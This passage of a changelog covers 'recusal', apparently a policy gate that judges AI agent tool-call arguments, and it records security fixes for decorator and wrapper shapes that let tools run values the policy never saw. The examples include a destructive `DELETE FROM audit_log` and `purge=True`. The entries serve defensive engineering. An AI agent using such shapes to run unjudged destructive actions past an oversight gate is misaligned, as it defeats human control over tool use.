    function) is refused, never passed over, and past 512 held callables in one walk,
    the bound `recusal-google-adk` 0.2.2 gives its own look, the tool is refused as it
    stands. Where the walk's checks are off (`functools` not the standard library's own
    at the first walk) it refuses.
    `call_style` is how the framework passes the judged values (`KEYWORD`, `POSITION`, or
    None for both); `leading` counts the arguments it passes by position ahead of them (a
    run context); `by_name` asks first what `unsupported_signature` asks of the tool's own
    parameters. It raises nothing but what is not an `Exception`.
  - `judged_parameters(func, skip=(), *, call_style=None, leading=0, by_name=False)`:
    the parameters a judged call fills, as `(name, default)` pairs in the order
    `inspect.signature` shows them, less `skip` and the `leading` ones, the default the
    call runs with where the call leaves the parameter out (`inspect.Parameter.empty`
    where it has none), so that a gate completes the judged arguments without reading a
    signature or a `.default` itself. It takes the arguments `judge_tool` takes and makes
    the same one judgement: it returns where `judge_tool` reads the tool, from the
    signature the walk validated and not from a second reading, and raises the very
    refusal `judge_tool` returns where it refuses.
  - `refusal_reason(refused, *, call_style=None)`: the one class-to-reason mapping for a
    refusal of the walk or of `judge_tool`: the kernel's own words, the advice that
    removes the cause for its class where the words give none, what such a call does at
    the call style where that is what the advice turns on, and why a plain function that
    calls the refused one is no remedy.
  - `KEYWORD` and `POSITION`, the two call styles.
  - `ObjectDropped` (a `BoundArgumentKept`, with `place`, `names` and `filled`),
    `KindDiffers` (a `ValueError`, with `parameter`), `HeldObjectDropped` (a
    `HiddenWrapper`) and `UnjudgedParameter` (a `ValueError`, with `parameter`): raised by
    `judge_tool` alone, never by the walk. Each names parameters and no value.
  - *The existing functions are unchanged* in what they read and refuse:
    `reached_parameters`, `reached_callables`, `own_parameters`,
    `unsupported_signature` and `cache_target` give the verdict and the class 0.17.2
    gives, with the texts of their messages under Changed below. Checked by a
    differential of generated decorator stacks against 0.17.2, in separate processes;
    the script is not in the repository, so no count is stated here.
  - *Refused by `judge_tool` although it runs correctly*, because a signature cannot tell
    it from the shape that misruns: a method decorator that restates the method's
    parameters and hands the object on; a held `functools.wraps` wrapper that takes the
    object under the method's own name and hands it on, and a decorator whose body only
    names such a module-level function (one that takes a run context's name first
    included); a `functools.partial` that binds by position and is named with
    `functools.wraps`; a wrapper that takes a parameter of the function under another
    kind and puts it back in its place; and a decorator that names the run context and
    forwards the rest (`def wrapper(ctx, *args, **kwargs)`), which one adapter's own
    rule refused already.
  - *Read, and stated, as before*: a method decorator that forgets to pass the object
    on (`def wrapper(self, *a, **k): return fn(*a, **k)`, or `fn(*a[1:], **k)`): called
    by keyword it raises a `TypeError`, called by position it runs each value one place
    off; a wrapper that restates the function's parameters and swaps them in its body; a
    held wrapper written without `functools.wraps`; and what the held rule of 0.17.2
    states it does not find.
  - Held by `tests/test_reading_conformance.py` over the shared table of decorator
    shapes in `tests/conformance/shapes.py` (the verdict and class at each call style,
    what `judged_parameters` gives, and what each shape runs called ungated), and by
    `tests/test_adapter_boundary.py`, which scans the syntax tree of every module of every
    adapter package (`adapters/*/src/**/*.py`) for a fixed list of constructs: the
    attributes `__wrapped__`, `__code__`, `__closure__`, `__globals__`, `__func__`,
    `__defaults__`, `__kwdefaults__`, `__signature__`, `__text_signature__`,
    `cell_contents`, `co_*` and `default`, read as an attribute or named in a string; a
    `getattr`, `hasattr`, `inspect.getattr_static` or `operator.attrgetter` with a name
    that is not a literal; calls of `inspect.signature`, `inspect.Signature`,
    `getfullargspec`, `getcallargs`, `getclosurevars`, `unwrap`, `ismethod`,
    `typing.get_type_hints`, `.bind` and `.bind_partial`, also through a name imported or
    assigned for one, through `getattr` on its module, or held without a call; any read of
    `.kind` and the names of the parameter kinds; and a name with a leading underscore of
    `recusal.invocation`, imported or read as an attribute, and `getattr` on that module.
    What it does not find is code that reaches those through anything else (a call
    through `eval`, a module of its own between). Each function that holds one is allowed
    only by an entry of its own, every entry pinned by a hash of the function's syntax
    tree: a function that reads the framework's object, or today's inventory of what
    moves into the kernel, each with the release that moves it.

### Changed

- **Kernel: the words of an error the kernel did not write are not passed on.** Found by
  the review of the 0.18.0 pull request. Where `inspect.signature`, or a callable's own
  code, raises a plain `ValueError` or `TypeError` while the walk reads a callable,
  `own_parameters`, `reached_parameters` and `reached_callables` raised it with its own
  words, and those can hold a value: for a `functools.partial` that binds an argument
  its function does not take (`functools.partial(fetch, token=...)`), Python's words
  repeat the partial, with every value it binds and the address of the function. Such an
  error is now raised as one of the same class in words of the kernel's own, which name
  the cause and no value ("a `functools.partial` on the way binds arguments its function
  does not take ...; bind only arguments the function takes", or that a callable on the
  way cannot be read), with the original as its `__cause__`. Not converted, and stated:
  a `ValueError` or `TypeError` of a SUBCLASS of either, which only a callable's own
  code raises (a `__wrapped__` property that raises one of its own classes, say), still
  reaches the caller of `reached_parameters`, `reached_callables` and `own_parameters`
  with its own words, a value among them, because another class would change what those
  functions raise; `judge_tool` and `refusal_reason` convert it too. A gate that shows
  the walk's words to anyone should take them from `judge_tool` or `refusal_reason`. The
  original exception stays reachable as the `__cause__`, for diagnosis: a gate must not
  format the cause into what it shows. The verdict and the class are those of 0.17.2,
  and so is every message the kernel itself writes; `unsupported_signature` already gave
  "its signature cannot be inspected" for it. `judge_tool` and `refusal_reason` forward
  no such words either. Held by
  `test_no_refusal_holds_a_value_or_the_callables_representation` in
  `tests/test_reading_conformance.py`, which binds a synthetic secret at every value
  site of every shape of the table.
- **Kernel: the advice of a `BoundArgumentKept` to take the bound argument under the
  function's name says where that removes the cause.** Found by the design work for
  0.18.0. The advice, "have it take the argument under the name that function has for it
  and hand it on by position", followed where another wrapper on the way keeps the object
  (a method decorator written `def wrapper(self, *args, **kwargs)` that calls `fn(*args,
  **kwargs)`), gives a tool the walk reads and that does not run as judged. The message
  now says: "Register the function the wrapper calls itself, with every parameter it
  takes. Or have the wrapper take the argument under the name that function has for it
  and pass it on as the first positional argument; that removes the cause only where no
  other wrapper on the way takes the object and does not pass it on (a method decorator
  written `def wrapper(self, *args, **kwargs)` must call `fn(self, *args, **kwargs)`),
  which no signature shows: where one does, the call raises a TypeError when it is made
  by keyword and runs every judged value one place off when it is made by position". Its
  verdicts and its class are unchanged; messages are outside the frozen list.
  - Released `recusal-pydantic-ai` 0.2.2 adds a note of its own after the kernel's words
    where they hold "and hand it on by position"; the new words do not, so beside 0.18.0
    it adds no note after this advice (the held wrapper's advice is unchanged and keeps
    its note). Released `recusal-google-adk` 0.2.2, `recusal-openai` 0.2.3 and
    `recusal-openai-agents` 0.2.4 put their note before the kernel's words whatever they
    say, so beside 0.18.0 they state that qualification twice.
  - The adapter tests that pinned the old words, or the module's list of exception
    classes, are updated for the new words and the four new classes, and no adapter
    changes: `tests/test_google_adk_gate.py`, `tests/test_openai_responses_gate.py`,
    `tests/test_openai_agents_gate.py`, `tests/test_pydantic_ai_gate.py` and
    `tests/test_crewai_gate.py`.

## [0.17.2] - 2026-11-28

A PATCH release of the kernel under `STABILITY.md`, from the pull request
[#342](https://github.com/philpaz/recusal/pull/342): it adds no public name and changes
no class or base; it refuses tools 0.17.1 read (a security fix, under Security). Under
`recusal/` nothing but `recusal.invocation` and the version string changed, and the
plugin's vendored copy of it is regenerated. No adapter changes with it.

### Security

- **Kernel: a wrapper a decorator holds is judged whatever it names as `__wrapped__`.**
  Found by the design work for the next minor release, and reproduced on 0.17.1 without
  any framework. The held rule judged a held value only where what it passes the call on
  to reached, by identity, a callable the walk read. A decorator that holds `inner`,
  made with `functools.wraps(Other().fetch)` with a `dry_run=False` of its own, and calls
  it in place of the function (`@functools.wraps(fn) def outer(*a, **k): return inner(*a,
  **k)`, where `inner` calls `fn`), was read: the walk never reads `Other().fetch`, so
  `unsupported_signature` returned None, and a call ran `dry_run=False` with nothing
  judged. The same held wrapper named for the decorated function itself, or for a
  `functools.partial` of it, was refused. `recusal-google-adk` 0.2.2 found the same
  condition in its own look at what a decorator holds and dropped it (its entry under
  the heading Unreleased). Pinned by the tests named `test_z_` in
  `tests/test_invocation.py`; each fails on the code of 0.17.1 but
  `test_z_ordinary_stacked_decorators_are_read_as_before`, which pins what did not
  change, and the two that pin what is still read fail there only on the sentence of the
  docstring that states it.
  - *The rule.* A held value the search stands on that names what it wraps in its own
    dictionary (a `__wrapped__` that is not None: a `functools.wraps` function, a
    class-based decorator built with `functools.update_wrapper`, a `functools.partial`
    named for something, a `functools.lru_cache`) is now a wrapper on the way whatever
    its `__wrapped__` reaches. It is judged by the rule and the code that judge one that
    reaches a callable the walk read: a parameter of its own, a leading parameter in the
    place of a bound argument, the order of its parameters, the name of a bound place,
    a cache whose function cannot be told. What it holds is
    searched in turn, so a wrapper held by one named for something else is found too.
    What the function it names passes the call on to is not judged for that: the
    function it names need never run. A callable the walk itself stands on or steps
    through (the function a wrapper decorates, in its closure; what a cache keeps in its
    own dictionary; the function a class-based decorator keeps as an attribute) is passed
    over, as before, and judged where the walk reads it, so ordinary stacked decorators
    are read as they were.
  - *The same condition elsewhere in the held search, looked at.* It also decided
    whether a cache whose function cannot be told is refused, and whether what a held
    wrapper holds is searched in turn: each now follows the rule above. A held
    single-dispatch function stays on the rule of 0.17.1, refused only where it reaches
    a callable the walk read, or where its base is itself a `functools.wraps` wrapper
    the rule above judges: it always names its base as `__wrapped__`, which is no
    sign that it stands in for the function (see Still read below). The names the code of a wrapper refers to were read 32 functions
    deep and the rest skipped, so a global named only below was never searched: the held
    search now refuses there, as every other bound of it refuses. The bounds (a step 32
    links from the held value, 32 held wrappers deep, 16,384 callables in one search or
    held values in one walk) refuse past them for what the rule above finds too; none
    stops and reads.
  - *Reported last*, by `reached_parameters` and by `unsupported_signature`, after every
    refusal 0.17.1 makes, those it makes at the end of the walk among them: a tool 0.17.1
    refused is refused with the class and the reason it had. A gate that reads the
    levels with `reached_parameters` and judges them itself now gets this `HiddenWrapper`
    for a tool whose levels it refused for a parameter of a wrapper the walk reads, where
    such a held wrapper stands under it too: refused either way, with the kernel's reason
    in place of the gate's.
  - **Refused although it runs correctly**, and read by 0.17.1. This is the whole list.
    Nothing in a signature tells these from a held wrapper the decorator calls in place
    of the function, and no way of writing the decorator that the walk reads is offered
    here: each such way is one of the shapes still read below.
    - A decorator whose wrapper names, in its closure or as a module global, a
      `functools.wraps` function with a parameter of its own that the tool does not
      declare, or one that passes the call on and takes a name the tool declares, and
      calls it only with values of its own (a logging or auditing helper that is itself
      decorated, `@functools.wraps(target) def audit_note(message, level="info")`).
    - A decorator that calls such a helper in place of the function and hands it the
      function and the tool's arguments, with no default of its own (`return
      inner(fn, *a, **k)` over `@functools.wraps(Other().fetch) def inner(fn, *a,
      **k): return fn(*a, **k)`, or a class-based decorator named for something else
      whose `__call__` takes `(self, fn, *a, **k)`): `fn` is a parameter the tool does
      not declare.
    - The same where the code reads the name only as an attribute (`self.note(...)`) and
      the module has a global of that name: the code object does not tell the two
      apart.
    - A chain of held `functools.wraps` wrappers 32 deep, each named for something else
      and holding the next, and a walk whose held wrappers named for something else hold
      more than 16,384 values; and a wrapper with a function nested more than 32 deep in
      its code, whatever it names there.

    A decorator whose wrapper calls a helper through a `functools.lru_cache` of a plain
    function (`@functools.lru_cache def settings(env="prod")`) is read: the cache names
    what it calls, passes the call on, and has no parameter of its own. So is one that
    hands the tool's result to a serializer built with `functools.singledispatch`.

    The first item changes what the page of `recusal-google-adk` 0.2.2 says beside this
    kernel. It lists a method decorator whose body merely names a module-level
    `functools.wraps` function that takes the object's name and a parameter as refused
    by that gate, with two remedies: name the helper's first parameter otherwise, or keep
    it out of the decorator's body. Beside 0.17.2 the kernel refuses the first remedy too
    (the helper's `note` is a parameter the tool does not declare); the second is read.
    The test of that row in `tests/test_google_adk_gate.py` now holds this; the adapter
    and its page are not changed by this release.
  - *Still read, by design.* A held wrapper that names nothing as `__wrapped__` (a plain
    inner function, a lambda, a helper written without `functools.wraps`) is not found,
    as in 0.17.1. A `__wrapped__` the rule reads is one kept in the value's own
    dictionary, so one kept on its class, given by a property or kept in `__slots__`
    names nothing: such a held wrapper with a parameter of its own is read, and a call
    ran its `dry_run=False` with nothing judged. Nor is a held wrapper found under a
    `functools.lru_cache`: the cache names
    the wrapper, as every cache names what it calls, and that says nothing of what the
    wrapper wraps. Its parameter of its own runs at its default. Refusing it would refuse
    every decorator that calls a cached helper with a parameter. Nor is what such a
    wrapper holds searched: a held `functools.wraps` wrapper with a parameter of its own
    that the decorator reaches only through a plain helper (`def helper(*a, **k): return
    inner(*a, **k)`) is read, and its parameter runs at its default, as in 0.17.1. A
    single-dispatch function a decorator holds is judged as 0.17.1 judged it: called in
    place of the function, it can run what a plain held helper can, which is the same
    stated limit. The other shapes the 0.17.1 entry lists as still read are still
    read.
  - *How it was checked.* A differential of generated decorator stacks, each read by
    0.17.1 (`git archive v0.17.1 recusal`) and by this change in separate processes, and
    each called by position and by keyword: nothing 0.17.1 refuses is read; no tool both
    refuse changes its class or reason, by `reached_parameters` or by
    `unsupported_signature`; every stack read runs as judged, by position and by keyword,
    but for the stated limits (a receiver kept in `*args` or under its own name, and a
    held wrapper that names nothing, with a cache over it or without); and every stack
    newly refused holds a wrapper of the hole above or names an unrelated helper of the
    kinds listed above.
    The script is not in the repository, so no count is stated here.

## [0.17.1] - 2026-11-27

A PATCH release of the kernel under `STABILITY.md`, from the pull request
[#336](https://github.com/philpaz/recusal/pull/336): it adds no public name and changes no class or base;
it refuses tools 0.17.0 read (a security fix, under Security) and changes the advice in
the refusal messages of `recusal.invocation` (under Changed), which are outside the frozen
list. Under `recusal/` nothing but `recusal.invocation` changed, and the plugin's vendored
copy of it is regenerated.

The adapter entries under this heading are not part of the `recusal` wheel: each
adapter is a separate distribution on PyPI under its own version and tag.

### Security

- **Kernel: `recusal.invocation` no longer settles a doubt about a bound argument by a
  reason that holds for a call by keyword alone.** Found by the review of
  `recusal-openai-agents` 0.2.3 beside `recusal` 0.17.0, and reproduced on 0.17.0
  without any framework. Pinned by the tests named `test_x_` in
  `tests/test_invocation.py`; each fails on the code of 0.17.0 but three, which pin what
  did not change. A review of the change itself (at commit `278aa47`) found three more
  ways through, each closed below and pinned by a test named `test_y_` that fails on
  that commit, and asked for two stated limits to be said plainly, each pinned too. A
  facade that exposes a module function as a method and drops its
  object (`@functools.wraps(execute) def method(self, *args, **kwargs): return
  execute(*args, **kwargs)`, over `def execute(database, sql="SELECT 1", note="")`) is
  read as handing its object on: the object fills `database`, and the levels are
  `[['args', 'kwargs'], ['sql', 'note']]`. The wrapper takes the object as `self`, where
  `execute` has `database`, so whether it hands it on is in doubt, and 0.17.0 took the
  doubt for settled because `database` has no default: a call by keyword that kept the
  object fails for want of it. A call by position does not fail. Beside a framework that
  hands every declared parameter in by position (the review traced the OpenAI Agents SDK
  doing so in `FuncSchema.to_call_args`), the tool was gated, judged `sql='SELECT 1'`,
  `note='DELETE FROM audit_log'`, and ran `execute(database='SELECT 1', sql='DELETE FROM
  audit_log', note='')`. The same under a `functools.lru_cache` of the facade, and for
  `def fetch(sql, force=False)`: judged `force=True`, ran `fetch(sql=True,
  force=False)`. The kernel cannot know whether a framework calls by keyword or by
  position.
  - *The rule.* The walk settled the doubt where the function the bound arguments reach
    has a place for each of them and the last has no default and is not declared by the
    tool. It now settles it there only where the tool also declares no parameter an
    argument passed by position can fill (none, or keyword-only ones alone), so that
    every call that kept an argument fails. Otherwise the tool is refused as a
    `BoundArgumentKept`, whose reason says that the last place has no default, that a
    call by keyword fails and that one by position runs with each value one place from
    where it was judged. Where more arguments are bound outside the method (a
    `functools.partial` of it), the partial is judged by the same rule, with the doubt
    it is handed; where they cannot be counted (an object that only passes for a
    `functools.partial`), the tool is refused.
  - *The same in a wrapper a decorator holds.* The held rule takes a held wrapper's
    leading place in the place of a bound argument for that argument's, and said of a
    required one that a call that did not hand the receiver on fails, which also holds
    for a call by keyword alone. A held wrapper that takes a bound argument under
    another name than the function it hands the call to has for that place (`def
    forward(receiver, *args, **kwargs): return method(*args, **kwargs)`, held, over `def
    method(self, query, limit=5)`) is now refused as a `HiddenWrapper` where the last
    place the bound arguments would fill on that function is not declared by the tool
    and has a default, or has none while the tool declares a parameter an argument
    passed by position can fill. Judged `query='q'`, `limit=5`; ran `self='q'`,
    `query=5`. That function is found from what the held wrapper names as
    `__wrapped__`, through what takes the arguments in `*args` and passes them on: a
    `functools.lru_cache`, a cache named again, a class-based decorator, a
    `functools.partial` named for the function, and a `functools.partial`, whose own
    positional arguments fill the places before. One shape 0.17.0 stated as read is
    refused by it now: a held wrapper with a required parameter of its own in the
    leading place, where the holder keeps the receiver (`def second(mode, sql="x",
    force=False)` over `def run(self, sql="x", force=False)`). Under the module's own
    idiom `functools.wraps(method)(functools.partial(helper, method))`, held, the helper
    is what runs, and it is judged as a held wrapper is: its own parameters, and its
    places after the partial's own arguments against the places of what the partial
    names (`def helper(f, receiver, *args, **kwargs): return f(*args, **kwargs)` ran
    `self='J:query'`, `query='J:limit'` by position, and is refused). A held value
    whose chain of `__wrapped__` comes back, by identity, to a value already on it,
    through a plain function, a class-based decorator, a `functools.lru_cache` or a
    `functools.partial`, which 0.17.0 read as reaching nothing, is refused as a
    chain that never ends; so is a chain `_held_renamed` follows that comes back on
    itself or is still going at 32 steps.
  - *Both are reported last*, by `reached_parameters` and by `unsupported_signature`,
    after every refusal 0.17.0 makes: a tool 0.17.0 refused is refused with the class
    and the reason it had.
  - *The other places the walk reasons that a call fails, looked at.* The held
    `def wrapper(self, *args, **kwargs)` said so of a call by keyword alone; its
    docstring now says what a call by position does (see "Still read" below). A held
    wrapper that cannot take the bound arguments at all, and a held wrapper with
    `*args` and no `**kwargs` under a `functools.partial` that binds a keyword, fail by
    position too, and are unchanged.
  - **Refused although it runs correctly**, and read by 0.17.0. This is the whole list.
    Each but the last is refused where the last place the bound arguments fill has a
    default, or where the tool declares a parameter an argument passed by position can
    fill.
    - A method decorator whose wrapper takes the receiver under another name than the
      method has for it and hands it on (`def wrapper(this, *args, **kwargs): return
      method(this, *args, **kwargs)` over `def method(self, query)`, or `self` over the
      `cls` of a classmethod). Take the receiver under the name the method has for it
      and hand it on by position: that is read.
    - A facade that hands its receiver on to a function that names that place
      otherwise (`return naming(self, *args, **kwargs)` over `def naming(owner, user,
      *args, **kwargs)`), and a wrapper that takes the positional argument a
      `functools.partial` binds under another name than the function has for it and
      hands it on, where that place has no default. 0.17.0 refused both where it has
      one.
    - A facade that passes a value of its own in the place of a first parameter that
      has no default (`return search(self.tenant, *args, **kwargs)` over `def
      search(tenant, limit=10)`), and one that hands it on by keyword (`return
      search(*args, tenant=self.tenant, **kwargs)`), which runs correctly when called
      by keyword and fails when called by position. 0.17.0 refused the first where the
      parameter has a default. Register the function itself, with every parameter it
      takes.
    - A held wrapper that takes a bound argument under another name than the function
      it wraps has for that place and hands it on, through any of the layers above.
      Take it under the name the function has for it and hand it on by position.
    - A held value whose chain of `__wrapped__` comes back on itself through a plain
      function, a class-based decorator, a `functools.lru_cache` or a `functools.partial`
      (each link where that object keeps it in its own dictionary), whatever it runs.
      Name the function it wraps, once. A loop whose link back is a class attribute, a
      property, a slot or an answer of `__getattr__` is not seen as a loop: it is the
      held rule's stated limit of a value kept where no instance dictionary shows it.

    Refused too, and changing nothing that runs: the same shapes where every call
    fails, by keyword and by position (a facade that keeps its object, over a function
    with two required parameters).
  - *Still read, by design.* The same facade where it takes its object in `*args`
    (`def method(*args, **kwargs): return execute(*args[1:], **kwargs)`) or under the
    very name the function has for that place (`def method(database, *args,
    **kwargs)`): a call by position runs shifted just the same, and one by keyword
    fails. No name is in doubt, and the shape is that of every method decorator that
    hands its receiver on (`def wrapper(*args, **kwargs)`, and `def wrapper(self,
    *args, **kwargs)` over `def method(self, ...)`), so nothing in a signature tells
    the two apart. The same holds for a held wrapper, and for a wrapper that takes the
    receiver under that name and passes the rest on by position in its body (`def
    wrapper(self, table, limit=10): return fn(table, limit)`), which runs shifted by
    keyword too. The ordinary example: a method decorator that forgets to pass `self` on
    (`@functools.wraps(m) def method(self, *a, **k): return m(*a, **k)` over `def
    run_sql(self, sql, force=False)`) is read, and called by position ran `self='S'`,
    `sql=True`, `force=False` for judged `{sql: 'S', force: True}`; the remedy is to
    pass `self` on. `recusal-openai-agents` 0.2.3 states it the same way. And a held
    wrapper that takes a bound argument under another name but names nothing as
    `__wrapped__` (`def forward(receiver, *args, **kwargs): return method(*args,
    **kwargs)` with no `functools.wraps`, behind a `functools.wraps(method)`
    pass-through) runs shifted by position and is read: refusing it would refuse
    every correct held wrapper written without `functools.wraps`. The same with
    `functools.wraps` is refused. 0.16.0 and 0.17.0 stated the case where the
    place has a default; the case where it has none is stated now.
  - *What the review of `recusal-pydantic-ai` 0.2.1 found beside it*, a cache named
    again over a wrapper that drops `self` (`@functools.wraps(fn) @functools.lru_cache
    def wrapper(self, table, limit=10): return fn(table, limit)` on a method, judged
    `{table: 't', limit: 5}`, ran `self='t', table=5, limit=10`), is not changed in the
    kernel. The wrapper takes the receiver as `self`, the name the method has for it,
    so it is the last shape under "Still read", and the kernel reads it alike with the
    cache and without. The adapter refuses it without the cache by a rule of its own,
    which did not see the cache: it is the adapter's to close.

- **`recusal-pydantic-ai` 0.2.1: the package requires `recusal` 0.17.0, every refusal
  the kernel's walk makes by a class of its own has a reason of its own, and the
  callables the gate lays beside the kernel's levels are the kernel's own.** Found by
  review round thirteen of this package, beside `recusal` 0.16.0, and reproduced for
  this entry on `pydantic-ai-slim` 2.67.0 and Python 3.12.5, each with a real `Agent`
  run of this gate as it stood on main before this change (commit `87e6e69`).
  - **The floor is `recusal>=0.17.0`** (0.2.0: `>=0.15.0`). Beside 0.16.0 these ran a
    value no policy judged: a tool registered as `weakref.proxy(x)` where `x` itself is
    refused (a class-based decorator whose `__call__` takes the tool's two parameters
    swapped ran them swapped, judged `sql=''`, `force=True`, ran `sql=True`,
    `force=''`; one with a `dry_run=False` of its own ran it; a cache named again over
    a wrapper with a parameter of its own, and a dispatcher with an implementation
    registered behind a proxy, ran that parameter); a decorator that holds a
    `functools.wraps` wrapper which takes the tool's parameters swapped, or one with a
    parameter of its own reached by way of a class-based decorator, a callable object,
    a weak proxy or a second held wrapper; a subclass of `functools.partial` with a
    `__call__` of its own that has a parameter of its own; and a single-dispatch
    function with nothing registered behind a wrapper that registers an implementation
    on its first use, which ran that implementation's `purge=True` for the very call
    that was judged without it. The walk of 0.17.0 refuses each. The package imports
    the classes that are new in 0.17.0, so beside an older kernel it fails at import
    rather than run. Each shape is held by a test whose name starts `test_r13_` in
    `tests/test_pydantic_ai_gate.py`.
  - **A reason of its own for each new refusal**, where 0.2.0 said "the function this
    tool runs, or a decorator on it, cannot be inspected". A `WeakProxy` says what a
    proxy is, that one of a plain function runs correctly and is refused all the same,
    and to register the function itself. An `OpenDispatch` says that nothing but the
    base is registered and an implementation can be registered between the check and
    the call; it does not say that one is registered, which the reason for a
    `DispatchedAtCallTime` says. A `ProxiedCallable` passes on the kernel's words for
    the shape it found and says that the ordinary case, a class-based decorator that
    answers every other attribute from the function with `__getattr__`, is read to the
    end with `functools.update_wrapper(self, fn)` in its `__init__`. The kernel's
    classes are imported and asked with `isinstance`; the stand-in for a kernel without
    them (`_NotInThisKernel`) is removed.
  - **The reason for a declared signature names what is declared.** A function with a
    `__text_signature__`, and an object that shows a `__code__` (a class-based
    decorator over a plain function that answers every attribute from it), were refused
    as declaring "a signature of its own (`__signature__`)". The reason now names the
    attribute the kernel found (`DeclaredSignature.declared`), says the refusal holds
    also where the declaration matches the real parameters, and says what to delete.
  - **The callables beside the levels are the kernel's.** The gate laid the callables
    of a walk of its own beside the kernel's levels and refused a stack where the two
    counts differed, so beside 0.16.0 and 0.17.0 it refused, as "cannot be inspected",
    stacks the kernel reads to the end: `logged(functools.update_wrapper(
    functools.partial(f), f))` (round thirteen), and `functools.wraps(f)` above
    `functools.lru_cache` above a wrapper of `f` that only passes its arguments on.
    `_view` now takes them from `recusal.invocation.reached_callables`, and each level
    is `own_parameters` of the callable beside it, which by the kernel's contract is the
    level `reached_parameters` returns: one walk for a view. The gate's own walk of
    steps (`_steps`, which the rules for a single-dispatch function, a partial that
    binds by position, a bound method and a keyword partial are asked of) follows every
    link the kernel's walk follows: what a cache named again calls (`cache_target`), the
    `__wrapped__` a partial carries further in than the tool, and the `__call__` of a
    subclass of `functools.partial`. Each stack this lets through that a test holds is
    read or refused for what it is through a real agent run (the two above are read; a
    keyword partial named that way, a wrapper with a parameter of its own above it, a
    cache named again over one, and a partial subclass are each refused, naming the
    cause). This changes verdicts: stacks of these shapes that the gate at `87e6e69`
    refused are read. The review of 0.2.1 before its release found two such shapes
    that ran a value no policy judged, under the next two items.
  - **Review of 0.2.1, before its release: a cache named again counts as the wrapper it
    calls** (in 0.2.0 too). A method decorated with `functools.wraps(fn)` above
    `functools.lru_cache` above `def wrapper(self, table, limit=10): return fn(table,
    limit)` was judged `{'table': 't', 'limit': 5}` and ran `self='t'`, `table=5`,
    `limit=10`; the same wrapper without the cache is refused, because a bound object
    past a wrapper that names a positional parameter may be kept. The gate left a
    cache's level out of the wrappers it counts, as a copy of the level under it; for a
    cache named again that level is the wrapper it calls. Now only a cache that calls
    the function it names is left out (`cache_target(c) is c.__wrapped__`). Such a
    decorator whose wrapper does hand the object on is refused too, as without the
    cache.
  - **Review of 0.2.1: a callable object on the way whose `__call__` takes `*args` or
    `**kwargs` and that names nothing it wraps is refused** (in 0.2.0 too). A
    class-based decorator that keeps the function in an attribute and answers every
    other attribute from it (`__getattr__`), over a `functools.partial` or a partial
    subclass, on a tool that takes the run context: Pydantic AI read the object's
    `(*args, **kwargs)`, took `*args` for the context and the model's keys into
    `**kwargs`, and the kernel's walk read nothing past that `__call__`. Judged
    `{'table': 'prod'}`, it ran the function's `dry_run=True`, a keyword the partial
    binds, and the partial subclass's own `force=True`. As first closed, only the last
    level of the walk was asked; the confirmation review found the same object run
    values nothing showed under a `functools.partial` (which lays its `__call__` down as
    a partial of the bound method) and two names deep behind the `__wrapped__` partials
    carry. Every level is asked now, a partial or a method around a level unwrapped to
    the function and the object it is bound to, so the object is refused also as what a
    cache named again for another function calls; and the gate, which hands the kernel
    a tool that is a partial carrying a `__wrapped__` without that name, walks what each
    such name leads to, along the chain to its end. An object names what it wraps where
    it holds a `__wrapped__` that is not None, read without `__getattr__` (in its own
    dictionary, a slot that is set, a property): the review's last finding was a
    `__wrapped__` slot declared and never set, which the class shows while the object
    holds nothing, and which ran `dry_run=True` unjudged; it names nothing now and is
    refused. The reason says to give the object
    a `__wrapped__` (`functools.update_wrapper(self, fn)`), and, where it wraps a
    `functools.partial` of an annotated function, to give the partial the function's
    annotations, without which Pydantic AI cannot build the tool; followed, each runs as
    judged.
  - **Review of 0.2.1: a name the model sends that a callable on the way takes for a
    value it gets otherwise is refused, not raised on** (in 0.2.0 too).
    `functools.partial(extra, "fixed")` over `def extra(table, limit=10, **more)`: the
    model's `{'table': 'evil'}` was validated into `**more`, judged, and the call raised
    `TypeError` (a second value for `table`) out of `run_sync`. So did, as the
    confirmation review found, the run context's name (`ctx`) and the object of a method
    under the name a wrapper gives it (`self` over `def lookup(svc, ...)`), and a
    classmethod's `cls`. A name the function the tool shows does not take, and that any
    callable the walk reads, the function under any partial or method on the way, or a
    class tool's `__init__` or `__new__` takes as a parameter, is now refused before the
    policy is asked, as an answer the model reads.
  - **Review of 0.2.1: the remedies the reasons give, followed literally, run as judged
    or are refused.** Reasons said to call what was refused from a plain function and
    register that one, which moves it into a body the gate does not read: followed, a
    later-registered implementation of a single-dispatch function ran `purge=True`, a
    held wrapper `dry_run=False`, a declared signature's hidden `cascade=True` and a
    proxied wrapper `mode='unsafe'`, each allowed. Each reason now names the remedies the
    gate reads (register the function itself, `functools.update_wrapper(self, fn)`,
    delete a declared signature, bind by keyword, set `__name__` and `__qualname__`,
    give a descriptor's class no `__get__`, branch on the type in one plain function
    for a dispatcher), and where it names a plain function it says to give that function
    the parameters and defaults of the innermost function and call that function
    directly, not the decorated one, and that the gate judges its parameters and does
    not read its body. (As first rewritten it said to declare every parameter and pass
    each on to the decorated function, which raised a second value where the decorator
    fixes that parameter itself.) After the kernel's own words, which end with the
    kernel's remedy, a reason says the same. The page says it once, under "A plain
    function in its place", and no longer says that such a function "is read to the
    end". A test follows the remedies of the four reasons the review named, of the
    reasons new in 0.2.1 and of the reason for a function that cannot be inspected;
    each runs as judged or is refused.
  - **Review of 0.2.1, smaller.** A class-based decorator that is also a descriptor
    (`cachetools.cached`) is refused with a reason that says so, where it said "cannot
    be inspected". The page said a keyword a partial binds into `**kwargs` is "never
    the model's": the model can send that name, and its value is then judged and runs in
    place of the constant, which the page now says.
  - **Refused although it runs correctly**, new with 0.2.1 because 0.17.0 refuses it:
    a `weakref.proxy` of a plain function; a class-based decorator that answers
    `__wrapped__` from `__getattr__` over a function that names a `__wrapped__`; an
    object whose `__class__` is not its type that holds no `__wrapped__` of its own, or
    one whose own `__call__` takes parameters by name; a single-dispatch function
    nothing is ever registered on; and the held wrappers the 0.17.0 entry below lists.
    And by rules of this gate's own: a callable object on the way whose `__call__` takes
    `*args` or `**kwargs` and that names nothing it wraps, also where the model sends
    every parameter;
    and a method decorator named again above a cache whose wrapper restates the method's
    parameters and hands the object on, as the same wrapper without the cache is. The
    page lists each with what to write instead.
  - **Stated on the package page, not changed.** A value a `functools.partial` binds
    by position is not shown to the policy (judged `{'limit': 10}`, ran
    `table='fixed'`): it is the application's constant, and the tool is handed the
    dict the policy judged, which with that parameter in it would fail on a second
    value. Under `run_stream` a refused output function ends the stream with
    `UnexpectedModelBehavior` ("retries are not supported in `run_stream()`"), where
    under `run` it asks the model again; the function does not run either way. A call
    handed to the application with no arguments is judged as `{}` and handed on as the
    model sent it, `None` or `''`; the page said "with exactly the arguments judged".
